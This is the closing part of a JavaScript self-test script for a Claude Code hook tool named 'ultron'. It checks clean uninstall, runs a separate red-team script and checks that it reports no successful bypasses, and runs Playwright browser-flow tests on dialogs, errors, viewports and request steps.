  const st3 = JSON.parse(fs.readFileSync(path.join(d, '.claude/settings.json'), 'utf8'));
  check('uninstall removes only ultron (foreign hook, data and features kept)', /UNINSTALLED/.test(r.out) && !fs.existsSync(path.join(d, '.claude/ultron/hook.mjs')) && st3.hooks.PreToolUse.some((g) => g.hooks.some((h) => h.command === 'echo theirs')) && !JSON.stringify(st3).includes('ultron/hook.mjs') && fs.existsSync(path.join(d, 'features.json')) && fs.existsSync(path.join(d, '.ultron')), r.out);
}

// ---------- red team (bypass attempts against hooks, gate, ledger, pkg) ----------
if (want('redteam')) {
  const r = spawnSync(process.execPath, [path.join(SKILL, 'scripts/redteam.mjs'), S, '--json'], { encoding: 'utf8', timeout: 600_000 });
  let j = null; try { j = JSON.parse((r.stdout || '').trim()); } catch {}
  check('red team: every bypass scenario is held', j && j.bypassed === 0, j ? (j.results || []).filter((x) => !x.held).map((x) => `${x.id} ${x.title}: ${x.detail || ''}`).join(' | ') : (r.stdout || '') + (r.stderr || ''));
}

// ---------- browser: dialog + error policies + v5 steps (NOT_RUN without Playwright) ----------
if (want('browser') && !argv.includes('--no-browser')) {
  const { launchBrowser } = await imp('_lib.mjs');
  const probe = await launchBrowser(tmp);
  if (!probe.browser) notRun.push(`browser tests (${probe.why})`);
  else {
    await probe.browser.close();
    const srv = spawn(process.execPath, [path.join(SKILL, 'tests/fixtures/flowapp.mjs'), '0'], { stdio: ['ignore', 'pipe', 'pipe'] });
    const base = await new Promise((res) => { let b = ''; srv.stdout.on('data', (x) => { b += x; const m = b.match(/ready (http\S+)/); if (m) res(m[1]); }); setTimeout(() => res(null), 10_000); });
    const d = fixture('browser', { 'package.json': '{"name":"b"}', 'features.json': JSON.stringify({ features: [
      { id: 'D1', title: 'unexpected confirm fails', passes: false, steps: ['goto /', 'click "Delete"', 'expect "Kept"'] },
      { id: 'D2', title: 'armed accept passes', passes: false, steps: ['goto /', 'accept dialog "Delete all"', 'click "Delete"', 'expect "Deleted"'] },
      { id: 'E1', title: 'uncaught exception fails', passes: false, steps: ['goto /throws', 'click "Go"', 'wait 300', 'expect "Throws"'] },
      { id: 'E2', title: '5xx fails', passes: false, steps: ['goto /five', 'click "Load"', 'expect "Done"'] },
      { id: 'E3', title: 'allowed error with reason', passes: false, allowErrors: [{ pattern: 'ResizeObserver loop', reason: 'benign browser warning' }], steps: ['goto /console', 'expect "Console"'] },
      { id: 'E4', title: 'console error fails by default', passes: false, steps: ['goto /console', 'expect "Console"'] },
      { id: 'V1', title: 'profiles really change the viewport', passes: false, steps: ['goto /width', 'expect "W390"', 'viewport desktop', 'goto /width', 'expect "W1280"', 'viewport tablet', 'goto /width', 'expect "W820"'] },
      { id: 'N1', title: 'v5 steps', passes: false, steps: ['goto /ok', 'fill "Name" = Ali', 'click "Save"', 'expect request POST /api/echo -> 201', 'expect /Saved \\d+/', 'expect dir rtl', 'expect url /^\\/ok$/', 'storage local k = v', 'reload', 'expect storage local k = v', 'POST /api/echo {} -> 201', 'expect json $.items.length = 2', 'expect header content-type contains json'] },
    ] }) });
    const r = run('flow.mjs', [d, '--all', '--base', base, '--json'], d);
    srv.kill();
    let j = null; try { j = JSON.parse(r.out.trim().split('\n').pop()); } catch {}
    const st = (id) => j && (j.results.find((x) => x.id === id) || {}).state;
    check('browser: unexpected dialog is dismissed and fails the step', st('D1') === FAIL && /unexpected dialog/.test((j.results.find((x) => x.id === 'D1') || {}).error || ''), r.out.slice(0, 400));
    check('browser: armed dialog is accepted', st('D2') === PASS, r.out.slice(0, 400));
    check('browser: uncaught exception and 5xx fail by default', st('E1') === FAIL && st('E2') === FAIL, r.out.slice(0, 400));
    check('browser: allowErrors needs a reason and works; default console error fails', st('E3') === PASS && st('E4') === FAIL, r.out.slice(0, 400));
    check('browser: phone/desktop/tablet profiles set the real viewport (390/1280/820)', st('V1') === PASS, JSON.stringify(j && j.results.find((x) => x.id === 'V1')).slice(0, 300));
    check('browser: v5 steps (request, regex, dir, url, storage, reload, JSON path, headers)', st('N1') === PASS, JSON.stringify(j && j.results.find((x) => x.id === 'N1')).slice(0, 400));
  }
}

fs.rmSync(tmp, { recursive: true, force: true });
if (failed.length) console.log(failed.map((f) => 'FAIL ' + f).join('\n'));
if (notRun.length) console.log(`NOT_RUN: ${notRun.join('; ')}`);
console.log(`selftest: ${pass}/${pass + failed.length} passed${notRun.length ? ` · ${notRun.length} group(s) NOT_RUN` : ''}`);
process.exit(failed.length ? 1 : notRun.length ? 2 : 0);
